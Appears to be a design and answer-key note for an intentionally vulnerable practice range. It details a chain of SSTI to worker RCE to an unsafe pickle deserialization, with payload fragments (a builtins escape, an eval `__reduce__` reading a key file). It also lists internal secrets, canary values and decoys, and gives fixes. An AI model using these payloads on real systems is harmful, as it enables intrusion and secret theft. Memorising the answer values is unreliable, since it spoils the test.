### DF-20 — boss chain: SSTI -> worker RCE -> config-svc unsafe deserialization -> RCE
- Files: `services/api/src/settings.ts` (template store/preview — the public
  entry), `services/worker/app.py` `_template_preview` (DF-15 SSTI sink, the
  internalnet foothold), `services/config-svc/app.py` `admin_reload`
  (`POST /internal/admin/reload` — the unsafe pickle sink and crown jewel).
- Class / Tier / Severity: unsafe deserialization (CWE-502) chained off SSTI/RCE
  and SSRF reach / T4 (four+ steps) / Crit; EXEC.
- Precondition: any tenant account (to store an email template). No admin, no
  cross-tenant access — the attacker weaponises their OWN branding template.
- Repro (fully black-box via the proxy):
  1. `PUT /api/v2/settings/email-template` with a Jinja2 SSTI payload that (a)
     escapes to builtins (`cycler.__init__.__globals__['__builtins__']`), (b)
     POSTs a base64 pickle to `http://config-svc:8000/internal/admin/reload`, and
     (c) renders config-svc's response.
  2. `POST /api/v2/settings/email-template/preview` → the worker renders the
     template = **DF-15 RCE on the worker** (internalnet).
  3. The worker POST hits config-svc, which `pickle.loads()` the body **before**
     checking the `X-Bundle-Sig` HMAC (deserialize-before-authenticate). The
     pickle's `__reduce__` is `(eval, ("open('/app/private/cluster_root.key').read()",))`
     → **RCE inside config-svc**, reading its crown-jewel key.
  4. config-svc echoes the file contents in its JSON response; the SSTI surfaces
     it as the rendered preview, which `GET /api/v2/settings/email-template/preview/:id`
     returns to the attacker.
- Proof: CN-DF20-BOSS = `service_secret(seed,'config-svc','cluster_root_key')`
  (`DFTR-CONFIG-...`). **Distinct from DF-11**: `cluster_root_key` is written to a
  private file and served by NO endpoint — verified absent from `/internal/config`
  (which serves api_key CN-DF11 + db_password CN-DF12). The only way to read it is
  code execution inside config-svc. Verified end-to-end for seed 1000:
  `CN-DF20-BOSS=DFTR-CONFIG-8339D2C263F03125`.
- Why it is the boss: it requires composing three primitives no single bug gives
  — SSTI→RCE to get onto internalnet (DF-15), the ability to POST into an
  internal-only service (SSRF reach), and the deserialization sink (DF-20) — to
  reach the one secret that is never exposed over any API.
- Fix: never `pickle.loads` untrusted/attacker-reachable input (use a signed,
  typed format and verify the signature BEFORE parsing); authenticate internal
  admin endpoints even on a trusted network (defense in depth); sandbox the
  worker's template rendering (fixes DF-15 and removes the foothold).

### Internal services (Part 6 — internalnet only, no route from proxy)
All three use the same seed formula as the canary map, so their secrets match
without the service reading the answer key. Verified reachable from the worker
(internalnet) and NOT from the api (no route — confirmed timeout):
- `config-svc` `/internal/config` → `api_key` (CN-DF11-SSRF, LIVE). Also
  `db_password`, `smtp_url`, `region`.
- `pay-gateway` `/internal/merchant` → `acquirer_key` `DFTR-PAY-...` (EXEC prize
  for DF-17 / boss chain). `/charge` + `/payout` trust caller amount/currency
  (DF-17 app-side bug planted later; gateway stays deliberately dumb).
- `idp` `/internal/signing-key` → `signing_key` `DFTR-IDP-...` (EXEC prize for
  DF-18/19 / boss chain). `/authorize` reflects `redirect_uri` unchecked (DF-18
  foothold) and mints a code for any email (DF-19 foothold); dangerous
  consumption lives in the api SSO callback added later.
- Canary-map registration for CN-DF17 / CN-DF18 is still `pending`; activate when
  those bugs go live (the service secrets above are already the correct values).

### Decoys implemented in Part 4
- DC-2: `GET /api/v2/invoices` returns sequential `INV-2026-#####` numbers but is
  strictly tenant-scoped (`where company_id = session.cid`). Safe.
- DC-4: `POST /api/v2/reports/query` with an invalid string `order` returns
  `{"error":"invalid_sort","message":"syntax error at or near \"...\""}` — looks
  like a leaked SQL error but no query is built from that input. Safe.
- DC-6: `POST /api/v2/integrations/webhooks/verify` — correct private-range block
  (incl 172.16/12), performs NO outbound fetch. Looks like the webhook SSRF sink
  but cannot make a request. Safe.

### Reachability design note (DF-08, DF-10 — deferred)
Pure self-signup gives the attacker only their own tenant. Cross-tenant DATA bugs
(DF-01/03/04/08) are reachable because their payload reads victim rows directly.
Privilege bugs (DF-09/DF-10) and workspace-switch (DF-08) need a foothold in a
seeded tenant. Planned foothold mechanisms (to build with those bugs):
- a seeded, discoverable **pending invite** to a victim tenant (breadcrumb) that
  the attacker can accept (drives DF-10 role mass-assignment, then DF-08 switch), or
- DF-08 implemented as "switch accepts any company_id the caller can name" gated by
  a membership row whose `status` is not checked — reachable after DF-10 creates a
  (removed) membership. These are T3 chains by construction.
